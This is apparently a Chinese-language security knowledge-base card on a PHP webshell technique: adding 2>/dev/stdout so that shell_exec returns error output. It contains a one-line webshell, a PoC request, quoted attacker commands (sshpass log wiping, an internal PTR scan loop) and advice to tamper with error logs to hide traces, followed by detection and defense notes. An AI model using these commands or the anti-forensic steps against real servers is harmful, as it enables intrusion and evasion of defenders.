---
id: web-php-rce-webshell-shell-exec-stderr-dev-stdout-visible
title: PHP shell_exec webshell 只回显 STDOUT：命令尾部加 2>/dev/stdout 把报错并入响应便于盲调试，漏加则 STDERR 落 Web 错误日志成为痕迹
type: scenario
domain: web
path: web/php/rce
technique: webshell-command-stderr-redirect-dev-stdout
tags:
- php
- webshell
- rce
- stderr
- stdout
- redirection
- shell-exec
- post-exploitation
- opsec
cve: []
severity: low
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1474
  verified_at: '2026-12-21T14:49:46+08:00'
  notes: '已对照原文 access log 与 error_log 证据核对：shell_exec 只回显 STDOUT，原文前人 webshell 的 GET 命令尾部普遍带 2>/dev/stdout，漏加重定向的报错落入 Web 错误日志（Connection timed out、sh: -c syntax error 等）；目录列举路径与文章一致；原文以痕迹观察形式出现未演示输出对比，severity=low 合理；原文未给产品名与版本，affected_versions 未设；dedup 仅自匹配，相关卡非同链。未验证点：PoC 未执行。'
url: /docs/web/php/rce/web-php-rce-webshell-shell-exec-stderr-dev-stdout-visible/
draft: false
kb_aliases:
- 2>/dev/stdout 回显报错
- webshell stderr 转 stdout
- shell_exec 看不到报错
- /dev/stdout 重定向调试
- webshell 命令报错回显
---

## 一句话结论

`shell_exec()` 只把命令的 STDOUT 作为返回值（`exec()` 同理，STDERR 不回传），webshell 执行命令看不到报错时，在命令尾部追加 `2>/dev/stdout` 把 STDERR 重定向到标准输出，错误信息就会随 HTTP 响应返回；原文被入侵服务器上前人的 webshell 命令普遍带这个尾巴，而没加的报错则落进 Web 服务器错误日志，反倒暴露了攻击者的操作。

## 原理

- PHP 的 `shell_exec($cmd)` 通过 `popen` 只捕获 stdout，stderr 不进返回值；`<?php echo shell_exec($_GET['c']); ?>` 这类一句话 webshell 因此只显示 stdout，`No such file or directory`、`Permission denied`、`Connection timed out` 等报错不可见。
- 在 shell 中 `2>/dev/stdout` 把文件描述符 2（stderr）重定向到 `/dev/stdout`（Linux 下指向当前进程 stdout 的管道写端），stderr 与 stdout 一起被 PHP 捕获并回显；`2>&1` 也可达到同样效果。
- 原文证据：服务器上前人 webshell 的 GET 参数命令尾部普遍带 `2>/dev/stdout`，例如 `./sshpass -p '***' ssh ... 'cp <log> <log>.2; echo > <log>' 2>/dev/stdout`、内网扫描脚本 `for i in $(seq 201 1 255); do ... done 2>/dev/stdout`。若写法有误（如 `2>/dev/stdout` 被放进内层引号或命令本身含未转义括号），仍会出现 `sh: -c: line 0: syntax error ...` 之类的报错。
- 反向线索：没有重定向的 stderr 会进入 Web 服务器/Apache 错误日志——原文作者正是从 `php_error_log`、`error_log` 里看到前人大量 `sh: -c: ...`、`Connection timed out`、`cannot stat` 等命令行错误，从而还原了其内网探测与打包等操作。

## 触发条件

- webshell 用 `shell_exec`/`exec` 等只返回 stdout 的执行函数，或无交互 TTY 环境。
- 目标 shell 为 sh/bash，`/dev/stdout` 存在（Linux/类 Unix）。
- 目标未禁用或限制 `/dev/stdout` 访问。

## 利用步骤

1. 在 webshell 的命令参数后追加 `2>/dev/stdout`，如传 `ls -al /path 2>/dev/stdout`。
2. 观察响应里是否出现权限拒绝、文件不存在等错误，据此调整路径/参数再执行。
3. 需要清理痕迹时去掉重定向并清空/篡改错误日志，避免报错进入 Web 服务器日志被防守方看到。

## PoC

```http
GET /courier/custom_template/1000/bN3dl0Aw.php?c=ls%20-alh%20/nonexistent%202%3E/dev/stdout HTTP/1.1
Host: <target>
```

原文同类命令形态（来自其 access log 中的 webshell 请求）：

```text
...?c=./sshpass -p '********' ssh ... 'cp <path>/<random>.log <path>/<random>.log.2; echo > <path>/<random>.log' 2>/dev/stdout
...?c=./sshpass -p '********' ssh ... 'for i in $(seq 201 1 255); do for j in $(seq 0 1 255); do echo "192.168.$i.$j:`dig +short ptr ...`"; done; done' 2>/dev/stdout
```

对比：不带 `2>/dev/stdout` 时，报错只写入 Web 服务器 error_log（原文 error_log 中可见 `Connection timed out.`、`sh: -c: line 0: syntax error` 等）。

## 变体与关联

- 变体：`2>&1`、bash 的 `|&` 同样能把 stderr 并入 stdout；Windows cmd 下用 `2>&1`。
- 关联：[[web-php-rce-appended-redirect-separator-visible-output]]（代码在命令后追加 `> /dev/null 2>&1` 时，用分隔符截断重定向恢复回显——本手法的反方向）。
- 关联：[[web-php-rce-godzilla-payload-command-exec-fallback-chain]]（不同执行函数的能力降级链）。
- 边界：`shell_exec` 被 disable_functions 禁用时不可用；`2>/dev/stdout` 只有放在由当前 shell 解析的位置才生效，写进内层命令字符串时是否生效取决于内层程序如何处理参数。

## 检测与防御

- 防御：`disable_functions` 禁用 `shell_exec`/`exec`/`system` 等；`open_basedir`；WAF 拦截参数中的 `/dev/stdout`、`2>&1`、`shell_exec`；Web 进程降权。
- 检测：请求参数中出现 `2>/dev/stdout`、`2>&1`、`/dev/stdout` 等重定向字样；error_log 出现大量来自同一来源的 `sh: -c:`、`Connection timed out`、`cannot stat`；将 access log 与 error_log 按时间对齐可还原 webshell 操作序列。
